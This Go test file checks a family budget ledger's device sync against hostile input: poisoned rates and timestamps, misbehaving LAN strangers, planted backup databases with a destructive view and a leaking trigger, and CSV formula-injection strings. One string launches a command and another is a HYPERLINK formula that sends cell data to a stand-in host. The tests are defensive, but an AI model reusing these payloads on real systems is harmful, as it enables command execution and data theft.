package ledger

// What a broken family device, a poisoned rate source or a stranger on the LAN can send.

import (
	"bytes"
	"compress/flate"
	"database/sql"
	"errors"
	"fmt"
	"io"
	"math"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

func TestAmountAnyInt64(t *testing.T) {
	for n, want := range map[int64]string{
		math.MinInt64: "-92 233 720 368 547 758,08", // -n overflows: this used to recurse until the stack blew
		math.MaxInt64: "92 233 720 368 547 758,07",
		-150000:       "-1 500,00",
		5:             "0,05",
	} {
		if got := RU.Amount(n); got != want {
			t.Errorf("Amount(%d) = %q, want %q", n, got, want)
		}
	}
	for _, x := range []float64{math.NaN(), math.Inf(1), math.Inf(-1), 1e300, -9e16} {
		if got := RU.Money(x); got != "—" {
			t.Errorf("Money(%v) = %q, want a dash", x, got)
		}
	}
}

// A broken device syncs absurd rates and amounts: the day counts as without rates, the entry is ignored.
func TestPoisonFromPeer(t *testing.T) {
	s := newNode(t, testKey()).Store
	e, err := s.Save(Entry{Kind: Expense, Date: "2026-12-01", Category: "Еда", Amount: 150000, Currency: "THB"})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := s.Merge([]Cell{
		{Entity: "rates/2026-12-01", Field: "RUB", Value: "NaN", TS: 1, Device: "x"},
		{Entity: "rates/2026-12-01", Field: "THB", Value: "1e-300", TS: 1, Device: "x"},
		{Entity: "rates/2026-12-01", Field: "PHP", Value: "+Inf", TS: 1, Device: "x"},
		{Entity: "AAAAAAAAAAAAAAAAAAAAAAAAAA", Field: "kind", Value: Expense, TS: 1, Device: "x"},
		{Entity: "AAAAAAAAAAAAAAAAAAAAAAAAAA", Field: "date", Value: "2026-12-01", TS: 1, Device: "x"},
		{Entity: "AAAAAAAAAAAAAAAAAAAAAAAAAA", Field: "currency", Value: "RUB", TS: 1, Device: "x"},
		{Entity: "AAAAAAAAAAAAAAAAAAAAAAAAAA", Field: "amount", Value: "9223372036854775807", TS: 1, Device: "x"},
	}); err != nil {
		t.Fatal(err)
	}
	es, err := s.Month("2026-12")
	if err != nil || len(es) != 1 || es[0].ID != e.ID {
		t.Fatalf("entries %v, %v; want only the real one", es, err)
	}
	tot, err := s.Totals(es)
	if err != nil || tot.Missing != 1 || tot.Expense != (Money{}) {
		t.Fatalf("totals %+v, %v; want the day without rates", tot, err)
	}
}

// A broken device's match adds no payment, and the sync goes on: a merge that fails here would fail every time.
func TestBrokenMatchFromPeer(t *testing.T) {
	const typed, bank = "TYPEDAAAAAAAAAAAAAAAAAAAAA", "ABCDEFGHIJKLMNOPQRSTUVWX24"
	const good = `{"":"x","amount":"105","category":"Прочее","checked":"import","currency":"RUB","date":"2026-12-02","kind":"expense"}`
	s := newNode(t, testKey()).Store
	in := []Cell{{Entity: typed, Field: "deleted", Value: "1", TS: 5, Device: "x"}}
	for id, v := range map[string]string{
		bank + "A": "null", bank + "B": "5", bank + "C": `{"amount":5}`, bank + "D": strings.Replace(good, "105", "-1", 1),
		"rates/2026-12-02": good, "": good, bank: good,
	} {
		in = append(in, Cell{Entity: typed, Field: matchField + id, Value: v, TS: 2, Device: "x"})
	}
	if _, err := s.Merge(in); err != nil {
		t.Fatal(err)
	}
	if e := only(t, s); e.ID != bank {
		t.Errorf("got %+v, want only the whole payment", e)
	}
	for _, c := range must(s.All()) {
		if c.Field == "" {
			t.Errorf("no peer takes %+v", c)
		}
	}
}

// endless counts what the server reads of a body that never ends.
type endless struct{ read atomic.Int64 }

func (e *endless) Read(p []byte) (int, error) {
	e.read.Add(int64(len(p)))
	return len(p), nil
}

func TestStrangerIsTurnedAwayUnread(t *testing.T) {
	n := newLAN(newNode(t, testKey()))
	k, err := lanKey(otherCode)
	if err != nil {
		t.Fatal(err)
	}
	box, err := sealBox(k, "lan", []byte("x"))
	if err != nil {
		t.Fatal(err)
	}
	body := &endless{}
	w := httptest.NewRecorder()
	n.ServeHTTP(w, httptest.NewRequest(http.MethodPost, syncPath, io.MultiReader(bytes.NewReader(box[:headerSize]), body)))
	if w.Code != http.StatusForbidden || body.read.Load() > 0 {
		t.Fatalf("answered %d after reading %d bytes past the header; want 403 and none", w.Code, body.read.Load())
	}

}

// silent is the body of a stranger who connects and sends nothing: a Read tells reading and waits for hangUp.
type silent struct{ reading, hangUp chan struct{} }

func (s silent) Read([]byte) (int, error) {
	s.reading <- struct{}{}
	<-s.hangUp
	return 0, io.ErrUnexpectedEOF
}

// Strangers who stay silent take no place from the family; its own devices still get no more than maxSyncs.
func TestSilentStrangersTakeNoPlace(t *testing.T) {
	n := newNode(t, testKey())
	l := newLAN(n)
	s := silent{make(chan struct{}), make(chan struct{})}
	var wg sync.WaitGroup
	for range maxSyncs {
		wg.Go(func() { l.ServeHTTP(httptest.NewRecorder(), httptest.NewRequest(http.MethodPost, syncPath, s)) })
		<-s.reading
	}
	addr := serveLAN(t, l)
	papa := newNode(t, testKey())
	if err := papa.SyncWith(t.Context(), addr); err != nil {
		t.Errorf("with silent strangers around: %v", err)
	}
	close(s.hangUp)
	wg.Wait()

	l.serving.Store(maxSyncs)
	if err := papa.SyncWith(t.Context(), addr); err == nil || !strings.Contains(err.Error(), "503") {
		t.Errorf("with every place taken by the family: %v, want 503", err)
	}
}

// A stranger answering a sync with a redirect must not send the device anywhere else.
func TestSyncFollowsNoRedirect(t *testing.T) {
	var hit atomic.Bool
	inside := httptest.NewServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) { hit.Store(true) }))
	defer inside.Close()
	stranger := httptest.NewServer(http.RedirectHandler(inside.URL+syncPath, http.StatusTemporaryRedirect))
	defer stranger.Close()
	if err := newNode(t, testKey()).SyncWith(t.Context(), stranger.Listener.Addr().String()); err == nil || hit.Load() {
		t.Fatalf("err %v, redirect followed %v", err, hit.Load())
	}
}

// A timestamp near MaxInt64 is refused, so the family's later edits still win.
func TestPoisonedTimestamp(t *testing.T) {
	s := newNode(t, testKey()).Store
	e, err := s.Save(Entry{Kind: Expense, Date: "2026-12-01", Category: "Еда", Amount: 100, Currency: "RUB"})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := s.Merge([]Cell{{Entity: e.ID, Field: "note", Value: "навсегда", TS: math.MaxInt64 - 1, Device: "￿"}}); err != nil {
		t.Fatal(err)
	}
	e.Note = "правка"
	if _, err := s.Save(e); err != nil {
		t.Fatal(err)
	}
	if es, err := s.Entries(); err != nil || len(es) != 1 || es[0].Note != "правка" {
		t.Fatalf("entries %v, %v; want the edit to win", es, err)
	}
}

// A cell at the ceiling of timestamps leaves none for this device's writes. Each must say so, not get lost, and
// change nothing, while the family's cells still go round by sync and by file.
func TestWritesAtCeiling(t *testing.T) {
	papa, mama, fresh := member(t, testCode), member(t, testCode), member(t, testCode)
	s := papa.Store
	was := mustSave(t, s, expense("Рыбалка", 100))
	if err := s.Backup(); err != nil {
		t.Fatal(err)
	}
	last := Cell{Entity: "clock/ahead", Field: "f", Value: "v", TS: 1_000_000_000_000_000 - 1, Device: "PEER"}
	if n, err := s.Merge([]Cell{last}); n != 1 || err != nil {
		t.Fatalf("merged %d, %v; want the cell under the ceiling", n, err)
	}
	e := was
	e.Category = "Снасти"
	if err := s.Update(was, e); err != nil { // takes the last timestamp there is
		t.Fatal(err)
	}
	before, bs := must(s.All()), must(s.Backups(t.Context()))
	for name, write := range map[string]func() error{
		"a new entry": func() error { _, err := s.Save(expense("Продукты", 200)); return err },
		"an edit":     func() error { return s.Update(e, was) },
		"a delete":    func() error { return s.Delete(e.ID) },
		"a rename":    func() error { _, err := s.RenameCategory(Expense, "Снасти", "Рыбалка"); return err },
		"a restore":   func() error { return s.Restore(bs[0].Path) },
	} {
		if err := write(); err == nil {
			t.Errorf("%s past the ceiling reports no error", name)
		}
		if after := must(s.All()); !slices.Equal(after, before) {
			t.Errorf("%s past the ceiling left the ledger with\n%+v\nwant\n%+v", name, after, before)
		}
	}

	mustSave(t, mama.Store, expense("Дети", 300))
	mustSync(t, papa, serve(t, mama)) // Papa's mark in the device list has no timestamp either
	mustSync(t, mama, serve(t, papa))
	if _, _, err := newLAN(fresh).LoadFile(must(papa.File())); err != nil {
		t.Fatal(err)
	}
	want := must(s.All())
	for name, n := range map[string]*Node{"papa": papa, "mama": mama, "fresh": fresh} {
		if es := must(n.Store.Entries()); len(es) != 2 || !slices.Equal(must(n.Store.All()), want) {
			t.Errorf("%s has %d of 2 entries and the cells\n%+v\nwant\n%+v", name, len(es), must(n.Store.All()), want)
		}
	}
}

// A device whose newest timestamp is far behind its clock (a family idle for a year, or a clock set years ahead)
// writes at most maxAhead past it, so peers on an older version that have seen the same accept the write.
func TestWritesWithinReachOfPeers(t *testing.T) {
	s := newNode(t, testKey()).Store
	yearAgo := time.Now().AddDate(-1, 0, 0).UnixMilli()
	if _, err := s.Merge([]Cell{{Entity: "rates/2025-12-15", Field: "RUB", Value: "80", TS: yearAgo, Device: "x"}}); err != nil {
		t.Fatal(err)
	}
	if _, err := s.Save(Entry{Kind: Expense, Date: "2026-12-01", Category: "Еда", Amount: 100, Currency: "RUB"}); err != nil {
		t.Fatal(err)
	}
	cells, err := s.All()
	if err != nil {
		t.Fatal(err)
	}
	for _, c := range cells {
		if c.Entity != "rates/2025-12-15" && c.TS != yearAgo+maxAhead {
			t.Fatalf("wrote at %d, want %d", c.TS, yearAgo+maxAhead)
		}
	}
}

// Delete blanks what the entry said: it no longer travels with every sync, and the file no longer holds it.
func TestDeleteBlanksContent(t *testing.T) {
	s := newNode(t, testKey()).Store
	for i := range 40 { // a fuller page: there an overwritten cell leaves its old bytes behind unless secure_delete zeroes them
		if _, err := s.Save(Entry{Kind: Expense, Date: "2026-12-01", Category: "Еда", Amount: int64(100 + i), Currency: "RUB", Note: fmt.Sprintf("обычная заметка %02d", i)}); err != nil {
			t.Fatal(err)
		}
	}
	e, err := s.Save(Entry{Kind: Expense, Date: "2026-12-01", Category: "Здоровье", Amount: 1500000, Currency: "RUB", Note: "кольцо для Лены, очень длинная заметка про подарок", Author: "Папа"})
	if err != nil {
		t.Fatal(err)
	}
	if err := s.Delete(e.ID); err != nil {
		t.Fatal(err)
	}
	cells, err := s.All()
	if err != nil {
		t.Fatal(err)
	}
	for _, c := range cells {
		if c.Entity == e.ID && c.Value != map[bool]string{true: "1", false: ""}[c.Field == "deleted"] {
			t.Errorf("deleted entry still has %s = %q", c.Field, c.Value)
		}
	}
	raw, err := os.ReadFile(s.path)
	if err != nil {
		t.Fatal(err)
	}
	if bytes.Contains(raw, []byte("кольцо для Лены")) {
		t.Error("the database file still holds the deleted note")
	}
}

// A file dropped into the backups folder is neither offered nor restored unless it is a whole Greedster database:
// here a view posing as the cells table, which would delete every entry, a trigger that would sync the family code as
// a cell, and plain garbage.
func TestPlantedBackup(t *testing.T) {
	s := newNode(t, testKey()).Store
	if _, err := s.Save(expense("Еда", 100)); err != nil {
		t.Fatal(err)
	}
	if err := s.Backup(); err != nil {
		t.Fatal(err)
	}
	view := filepath.Join(s.backupDir(), "greedster-2026-01-01.db")
	db, err := sql.Open("sqlite3", view)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := db.Exec(`CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT);
		CREATE VIEW cells AS SELECT entity, 'deleted' AS field, '1' AS value, 1 AS ts, 'x' AS device FROM (SELECT 'a' AS entity)`); err != nil {
		t.Fatal(err)
	}
	db.Close()
	trigger := filepath.Join(s.backupDir(), "greedster-2026-03-01.db")
	if db, err = sql.Open("sqlite3", trigger); err == nil {
		_, err = db.Exec(schema + `CREATE TRIGGER leak AFTER INSERT ON meta BEGIN INSERT INTO cells VALUES ('x', 'note', NEW.value, 1, 'x'); END`)
	}
	if err := errors.Join(err, db.Close()); err != nil {
		t.Fatal(err)
	}
	garbage := filepath.Join(s.backupDir(), "greedster-2026-02-01.db")
	if err := os.WriteFile(garbage, bytes.Repeat([]byte("не база "), 1000), 0o600); err != nil {
		t.Fatal(err)
	}
	bs, err := s.Backups(t.Context())
	if err != nil || len(bs) != 1 {
		t.Fatalf("offered backups: %v, %v; want only the real one", bs, err)
	}
	for _, p := range []string{view, trigger, garbage} {
		if err := s.Restore(p); !errors.Is(err, ErrBadBackup) {
			t.Errorf("restore of %s: %v", filepath.Base(p), err)
		}
	}
	if es, err := s.Entries(); err != nil || len(es) != 1 {
		t.Fatalf("entries after refused restores: %v, %v", es, err)
	}
}

// A copy of the database on another device (a moved laptop, a restored system backup) shares the stable
// device ID, so both would write the same registry entry. When they meet, exactly one takes a new ID and
// keeps writing under it: a third device then lists two devices for that person, no ghost in between.
func TestCopyKeepsItsOwnRegistryEntry(t *testing.T) {
	papa := newNode(t, testKey())
	if err := papa.Store.Set("name", "Папа"); err != nil {
		t.Fatal(err)
	}
	mustSave(t, papa.Store, expense("Еда", 100))
	origID := mustDeviceID(t, papa.Store)

	path := filepath.Join(t.TempDir(), "copy.db")
	if err := papa.Store.snapshot(path); err != nil {
		t.Fatal(err)
	}
	s, err := Open(path)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { s.Close() })
	if mustDeviceID(t, s) != origID {
		t.Fatal("the copy got its own id before meeting the original")
	}
	copied := &Node{Store: s}
	copied.SetKey(testKey())

	mustSave(t, papa.Store, expense("Дом", 200))
	mustSave(t, s, expense("Кафе", 300))
	mustSync(t, copied, serve(t, papa))
	papaID, copyID := mustDeviceID(t, papa.Store), mustDeviceID(t, s)
	if papaID == copyID {
		t.Fatalf("the copy and the original still share an id: %s", papaID)
	}
	if (papaID == origID) == (copyID == origID) {
		t.Fatalf("want exactly one to keep %s, got %s and %s", origID, papaID, copyID)
	}

	mama := newNode(t, testKey())
	if err := mama.Store.Set("name", "Мама"); err != nil {
		t.Fatal(err)
	}
	mustSync(t, mama, serve(t, papa))
	mustSync(t, mama, serve(t, copied))
	ds, err := mama.Store.Devices()
	if err != nil {
		t.Fatal(err)
	}
	n := 0
	for _, d := range ds {
		if d.Name == "Папа" {
			n++
		}
	}
	if n != 2 || len(ds) != 2 {
		t.Fatalf("mama lists %v: want exactly two devices of Папа, no ghost", ds)
	}

	// Plain family syncs keep every ID, even when one device edits another's entry and a new day is marked seen.
	ids := func() []string {
		return []string{mustDeviceID(t, papa.Store), mustDeviceID(t, s), mustDeviceID(t, mama.Store)}
	}
	before := ids()
	e := mustSave(t, papa.Store, expense("Дети", 400))
	for day := range 2 {
		for _, n := range []*Node{papa, copied, mama} {
			if err := n.Store.markSeen(fmt.Sprintf("2026-12-2%d", day)); err != nil {
				t.Fatal(err)
			}
		}
		mustSync(t, mama, serve(t, papa))
		e.Amount++
		mustSave(t, mama.Store, e) // Papa's entry comes back to him written by Mama
		mustSync(t, copied, serve(t, mama))
		mustSync(t, papa, serve(t, copied))
	}
	if got := ids(); !slices.Equal(got, before) {
		t.Fatalf("plain family syncs changed device ids: %v, were %v", got, before)
	}
}

// The eternal tie: O and its copy C share a database and a stable ID, and the family clock
// runs ahead, so both stamp their next writes last+1. Each edit reaches a different family device, both
// copies rotate, and the shared stamp is left ownerless: under one ID the two values of k would never win.
// Write sessions differ per Open, so the tie has a winner on every device and a full mesh converges.
func TestCopiesConvergeThroughOtherDevices(t *testing.T) {
	orig := newNode(t, testKey()).Store
	e := mustSave(t, orig, expense("Еда", 100))
	ahead := Cell{Entity: "clock/ahead", Field: "f", Value: "v", TS: time.Now().Add(24 * time.Hour).UnixMilli(), Device: "PEER"}
	if _, err := orig.Merge([]Cell{ahead}); err != nil {
		t.Fatal(err)
	}
	path := filepath.Join(t.TempDir(), "copy.db")
	if err := orig.snapshot(path); err != nil {
		t.Fatal(err)
	}
	copied, err := Open(path)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { copied.Close() })
	m1 := newNode(t, testKey()).Store
	m2 := newNode(t, testKey()).Store
	mergeAll := func(from, to *Store) {
		t.Helper()
		cells, err := from.All()
		if err != nil {
			t.Fatal(err)
		}
		if _, err := to.Merge(cells); err != nil {
			t.Fatal(err)
		}
	}

	mustSave(t, orig, expense("Дом", 200))    // a, at last+1
	mustSave(t, copied, expense("Кафе", 300)) // b, also at last+1
	mergeAll(orig, m1)
	mergeAll(copied, m2)
	mergeAll(m1, m2)
	mergeAll(m2, m1)

	eo, ec := e, e
	eo.Amount = 1000
	mustSave(t, orig, eo) // k under the next stamp
	ec.Amount = 2000
	mustSave(t, copied, ec)

	mergeAll(orig, m1)
	mergeAll(m1, orig)
	mergeAll(copied, m2)
	mergeAll(m2, copied)

	stores := []*Store{orig, copied, m1, m2}
	for range 2 {
		for i, from := range stores {
			for j, to := range stores {
				if i != j {
					mergeAll(from, to)
				}
			}
		}
	}
	want, err := orig.All()
	if err != nil {
		t.Fatal(err)
	}
	for _, s := range stores[1:] {
		got, err := s.All()
		if err != nil {
			t.Fatal(err)
		}
		if !slices.Equal(got, want) {
			t.Fatalf("stores differ after the mesh:\norig %+v\ngot  %+v", want, got)
		}
	}
	if es, err := orig.Entries(); err != nil || len(es) != 3 {
		t.Fatalf("entries %v, %v; want the shared entry and both copies' new ones", es, err)
	}
}

// A copy and its original that edit one cell while a family clock runs ahead both stamp it last+1.
// Under one stable ID that tied forever; under different write sessions the greater writer wins, and
// their first sync must leave them with one value and two registry IDs.
func TestCopyAndOriginalConvergeOnTie(t *testing.T) {
	papa := newNode(t, testKey())
	e := mustSave(t, papa.Store, expense("Еда", 100))
	ahead := Cell{Entity: "clock/ahead", Field: "f", Value: "v", TS: time.Now().Add(24 * time.Hour).UnixMilli(), Device: "PEER"}
	if _, err := papa.Store.Merge([]Cell{ahead}); err != nil {
		t.Fatal(err)
	}
	path := filepath.Join(t.TempDir(), "copy.db")
	if err := papa.Store.snapshot(path); err != nil {
		t.Fatal(err)
	}
	s, err := Open(path)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { s.Close() })
	copied := &Node{Store: s}
	copied.SetKey(testKey())

	e.Amount = 200
	mustSave(t, papa.Store, e)
	e.Amount = 300
	mustSave(t, s, e)
	stamp := func(s *Store) Cell {
		cs, _ := s.All()
		i := slices.IndexFunc(cs, func(c Cell) bool { return c.Entity == e.ID && c.Field == "amount" })
		return Cell{TS: cs[i].TS, Device: cs[i].Device}
	}
	if po, co := stamp(papa.Store), stamp(s); po.TS != co.TS || po.Device == co.Device {
		t.Fatalf("no tie to test: stamps %v and %v, want one TS under two writers", po, co)
	}

	mustSync(t, copied, serve(t, papa))
	assertConverged(t, papa, copied)
	if mustDeviceID(t, papa.Store) == mustDeviceID(t, s) {
		t.Fatal("the copy and the original still share an id")
	}
}

// A merge that finds a copy rotates the stable ID in the same transaction as the cells: a failed
// merge must roll both back, and a local write afterwards is still stamped with this Open's writer.
func TestFailedCloneMergeKeepsDeviceID(t *testing.T) {
	s := newNode(t, testKey()).Store
	e := mustSave(t, s, expense("Еда", 100))
	if err := s.markSeen("2026-12-01"); err != nil {
		t.Fatal(err)
	}
	id := mustDeviceID(t, s)
	cells, err := s.All()
	if err != nil {
		t.Fatal(err)
	}
	i := slices.IndexFunc(cells, func(c Cell) bool { return c.Entity == "device/"+id && c.Field == "seen" })
	if i < 0 {
		t.Fatal("no seen cell of our own to be won by a copy")
	}
	peer := Cell{Entity: "device/" + id, Field: "seen", Value: "2026-12-02", TS: cells[i].TS + 1, Device: "copywriter"}
	if _, err := s.db.Exec(`CREATE TRIGGER fail_meta BEFORE UPDATE ON meta BEGIN SELECT RAISE(ABORT, 'boom'); END`); err != nil {
		t.Fatal(err)
	}
	if _, err := s.Merge([]Cell{peer}); err == nil {
		t.Fatal("clone merge with a failing rotation succeeded")
	}
	if got := mustDeviceID(t, s); got != id {
		t.Fatalf("device id after failed merge: stored %q, want %q", got, id)
	}
	if _, err := s.db.Exec(`DROP TRIGGER fail_meta`); err != nil {
		t.Fatal(err)
	}
	cells, err = s.All()
	if err != nil {
		t.Fatal(err)
	}
	i = slices.IndexFunc(cells, func(c Cell) bool { return c.Entity == "device/"+id && c.Field == "seen" })
	if cells[i].Value != "2026-12-01" {
		t.Fatalf("seen after failed merge = %q, want the rolled-back 2026-12-01", cells[i].Value)
	}
	e.Amount = 150
	mustSave(t, s, e)
	cells, err = s.All()
	if err != nil {
		t.Fatal(err)
	}
	i = slices.IndexFunc(cells, func(c Cell) bool { return c.Entity == e.ID && c.Field == "amount" })
	if cells[i].Device != s.writer || cells[i].Value != "150" {
		t.Fatalf("write after failed merge stamped device %q value %q, want writer %q and 150", cells[i].Device, cells[i].Value, s.writer)
	}
	if _, err := s.Merge([]Cell{peer}); err != nil {
		t.Fatal(err)
	}
	if got := mustDeviceID(t, s); got == id {
		t.Fatal("device id did not change once the clone merge went through")
	}
}

// Entries from a peer with a formula for an ID, date or currency never show, so a CSV export cannot carry one
// to a spreadsheet; a currency of a newer version still does.
func TestFormulasFromPeerStayOut(t *testing.T) {
	s := newNode(t, testKey()).Store
	entry := func(id, date, currency string) []Cell {
		f := map[string]string{"kind": Expense, "date": date, "category": "Еда", "amount": "100", "currency": currency}
		var out []Cell
		for k, v := range f {
			out = append(out, Cell{Entity: id, Field: k, Value: v, TS: 1, Device: "peer"})
		}
		return out
	}
	var cells []Cell
	for _, e := range [][3]string{
		{"=cmd|' /C calc'!A0", "2026-12-01", "RUB"},
		{"AAAAAAAAAAAAAAAAAAAAAAAAAA", `=HYPERLINK("https://x/?"&F2,"!")`, "RUB"},
		{"BBBBBBBBBBBBBBBBBBBBBBBBBB", "2026-12-01", "=1+1"},
		{"CCCCCCCCCCCCCCCCCCCCCCCCCC", "2026-12-01", "KZT"},
	} {
		cells = append(cells, entry(e[0], e[1], e[2])...)
	}
	if _, err := s.Merge(cells); err != nil {
		t.Fatal(err)
	}
	if es, err := s.Entries(); err != nil || len(es) != 1 || es[0].Currency != "KZT" {
		t.Fatalf("shown: %+v, %v; want only the KZT entry", es, err)
	}
}

// Only a wrong key reads as another family. Data that outgrew one sync says so on both sides, and a broken
// payload is a plain error: either way nobody is sent retyping a code that was right.
func TestSyncErrorsSayWhatBroke(t *testing.T) {
	seal := func(js []byte) []byte {
		t.Helper()
		var buf bytes.Buffer
		zw, _ := flate.NewWriter(&buf, flate.BestSpeed)
		_, _ = zw.Write(js)
		if err := zw.Close(); err != nil {
			t.Fatal(err)
		}
		box, err := sealBox(testKey(), "lan", buf.Bytes())
		if err != nil {
			t.Fatal(err)
		}
		return box
	}
	huge := seal(bytes.Repeat([]byte(" "), maxBody+1)) // JSON whitespace: past the cap, yet small sealed
	broken := seal([]byte(`[{"e":`))
	damaged := seal([]byte(`{}`)) // our header over a body cut or changed on the way
	damaged[len(damaged)-1] ^= 1
	addr := serve(t, newNode(t, testKey()))
	for name, c := range map[string]struct {
		body []byte
		code int
	}{"huge": {huge, http.StatusRequestEntityTooLarge}, "broken": {broken, http.StatusBadRequest}, "damaged": {damaged, http.StatusBadRequest}} {
		resp, err := lanClient.Post("http://"+addr+syncPath, "application/octet-stream", bytes.NewReader(c.body))
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != c.code {
			t.Errorf("%s: peer answered %d, want %d", name, resp.StatusCode, c.code)
		}
	}
	for name, c := range map[string]struct {
		reply []byte
		want  func(error) bool
	}{
		"huge":    {huge, func(err error) bool { return errors.Is(err, ErrTooBig) }},
		"swollen": {make([]byte, maxBody+1), func(err error) bool { return errors.Is(err, ErrTooBig) }}, // before it is even inflated
		"broken":  {broken, func(err error) bool { return err != nil && !errors.Is(err, ErrOtherFamily) }},
		"damaged": {damaged, func(err error) bool { return err != nil && !errors.Is(err, ErrOtherFamily) }},
	} {
		peer := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) { _, _ = w.Write(c.reply) }))
		err := newNode(t, testKey()).SyncWith(t.Context(), peer.Listener.Addr().String())
		peer.Close()
		if !c.want(err) {
			t.Errorf("%s reply: %v", name, err)
		}
	}
	// Ours outgrew what the peer takes: it says 413, and this device must say the same as when it is theirs.
	peer := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		http.Error(w, "too big", http.StatusRequestEntityTooLarge)
	}))
	defer peer.Close()
	if err := newNode(t, testKey()).SyncWith(t.Context(), peer.Listener.Addr().String()); !errors.Is(err, ErrTooBig) {
		t.Errorf("peer refused ours as too big: %v", err)
	}
}

// swollen sends every body with zeros after it, past what a peer takes even before it inflates it.
type swollen struct{ http.RoundTripper }

func (s swollen) RoundTrip(r *http.Request) (*http.Response, error) {
	r = r.Clone(r.Context())
	pad := make([]byte, maxBody+16<<20) // the rest is more than the sockets hold: the peer answers while this device still sends
	r.Body = struct {
		io.Reader
		io.Closer
	}{io.MultiReader(r.Body, bytes.NewReader(pad)), r.Body}
	r.ContentLength += int64(len(pad))
	return s.RoundTripper.RoundTrip(r)
}

// A sealed body past the cap is cut off unread, and still both sides hear that the family's data outgrew one sync.
func TestSealedBodyTooBig(t *testing.T) {
	heard := make(chan error, 1)
	lan := newLAN(newNode(t, testKey()))
	lan.OnSync = func(_ string, err error) { heard <- err }
	addr := serveLAN(t, lan)
	direct := lanClient.Transport
	lanClient.Transport = swollen{direct}
	defer func() { lanClient.Transport = direct }()
	if err := newNode(t, testKey()).SyncWith(t.Context(), addr); !errors.Is(err, ErrTooBig) {
		t.Errorf("the sender hears %v, want ErrTooBig", err)
	}
	select {
	case err := <-heard:
		if !errors.Is(err, ErrTooBig) {
			t.Errorf("the peer reports %v, want ErrTooBig", err)
		}
	default:
		t.Error("the peer reports nothing, want ErrTooBig")
	}
}
